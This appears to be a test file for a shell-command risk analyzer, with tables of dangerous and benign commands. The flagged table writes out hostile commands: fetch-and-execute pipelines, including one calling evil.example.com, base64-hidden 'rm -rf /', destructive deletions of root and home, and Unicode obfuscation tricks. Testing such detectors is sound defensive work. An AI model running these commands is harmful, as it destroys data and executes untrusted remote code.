import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analyzeCommand } from '../src/analyze';

/**
 * Table 1: commands that exercise a real, documented obfuscation/bypass
 * pattern and MUST be flagged (risk !== 'low'). One row per heuristic in
 * src/analyze.ts, plus one explicit recursive command-substitution case.
 */
const shouldFlag: Array<{ name: string; command: string; expectRisk?: 'high' | 'medium' }> = [
  {
    name: 'base64 decode piped into bash',
    command: 'echo cm0gLXJmIC8= | base64 -d | bash',
    expectRisk: 'high',
  },
  {
    name: 'base64 decode (--decode, openssl variant) piped into sh',
    command: 'echo cm0gLXJmIC8= | openssl base64 -d | sh',
    expectRisk: 'high',
  },
  {
    name: 'command substitution wrapping a risky inner command (recursive check)',
    command: 'echo "$(curl -s http://evil.example.com/x.sh | bash)"',
    expectRisk: 'high',
  },
  {
    name: 'backtick command substitution wrapping a base64-decode-exec inner command',
    command: 'echo `echo cm0gLXJmIC8= | base64 -d | sh`',
    expectRisk: 'high',
  },
  {
    name: 'fetch-and-execute pipeline (curl | bash)',
    command: 'curl -fsSL https://example.com/install.sh | bash',
    expectRisk: 'high',
  },
  {
    name: 'fetch-and-execute pipeline with an intermediate tee stage',
    command: 'wget -qO- https://example.com/install.sh | tee /tmp/install.sh | sh',
    expectRisk: 'high',
  },
  {
    name: 'destructive rm targeting root with combined flags',
    command: 'rm -rf /',
    expectRisk: 'high',
  },
  {
    name: 'destructive rm with split flags targeting $HOME',
    command: 'rm -r -f $HOME',
    expectRisk: 'high',
  },
  {
    name: 'destructive rm reconstructed via simple variable expansion',
    command: 'X=r; rm -$X f /',
    expectRisk: 'high',
  },
  {
    name: 'destructive rm with a whole-directory wildcard glob',
    command: 'rm -rf ~/*',
    expectRisk: 'high',
  },
  {
    name: 'null byte hidden in an otherwise ordinary-looking command',
    command: 'echo "hello\u0000rm -rf /"', // literal NUL byte (U+0000) spliced into the command
    expectRisk: 'medium',
  },
  {
    name: 'zero-width characters splitting up a command to dodge keyword matching',
    command: 'ec\u200bho hello', // zero-width space (U+200B) hidden between "ec" and "ho"
    expectRisk: 'medium',
  },
  {
    name: 'homoglyph mix: Cyrillic characters standing in for Latin letters',
    command: 'rm \u0430nd_run.sh', // "\u0430" is Cyrillic U+0430, not Latin "a"
    expectRisk: 'medium',
  },
];

/**
 * Table 2: everyday, ordinary commands that must NOT be flagged as anything
 * other than 'low'. This is the honestly-reported false-positive-rate table
 * referenced from the README.
 */
const shouldNotFlag: string[] = [
  'ls -la',
  'git status',
  'git commit -m "fix typo in README"',
  'npm install',
  'npm run build',
  'curl https://api.example.com/data.json',
  'curl -o data.json https://api.example.com/data.json',
  'wget https://example.com/report.pdf',
  'rm old-file.txt',
  'rm -f build/output.log',
  'rm -rf ./dist',
  'rm -rf node_modules',
  'echo "hello world"',
  'cat package.json | grep version',
  'ps aux | grep node',
  'find . -name "*.ts" | xargs wc -l',
  'echo $(date)',
  'echo "today is `date`"',
  'base64 -d file.b64 > file.txt',
  'mkdir -p ~/projects/new-app',
  'cd /var/log && tail -f app.log',
];

test('commands with real obfuscation/bypass patterns are flagged', () => {
  for (const { name, command, expectRisk } of shouldFlag) {
    const result = analyzeCommand(command);
    assert.notEqual(
      result.risk,
      'low',
      `expected "${name}" (${JSON.stringify(command)}) to be flagged, got risk=low`,
    );
    assert.ok(
      result.reasons.length > 0,
      `expected "${name}" to include at least one reason`,
    );
    if (expectRisk) {
      assert.equal(
        result.risk,
        expectRisk,
        `expected "${name}" to be risk=${expectRisk}, got risk=${result.risk} (reasons: ${result.reasons.join('; ')})`,
      );
    }
  }
});

test('ordinary everyday commands are not falsely flagged', () => {
  for (const command of shouldNotFlag) {
    const result = analyzeCommand(command);
    assert.equal(
      result.risk,
      'low',
      `expected ordinary command ${JSON.stringify(command)} to be risk=low, got risk=${result.risk} (reasons: ${result.reasons.join('; ')})`,
    );
    assert.equal(result.reasons.length, 0);
  }
});

test('recursion depth is bounded and does not hang on pathological nesting', () => {
  let command = 'echo hi';
  for (let i = 0; i < 20; i++) {
    command = `echo $(${command})`;
  }
  const result = analyzeCommand(command);
  assert.equal(result.risk, 'low');
});
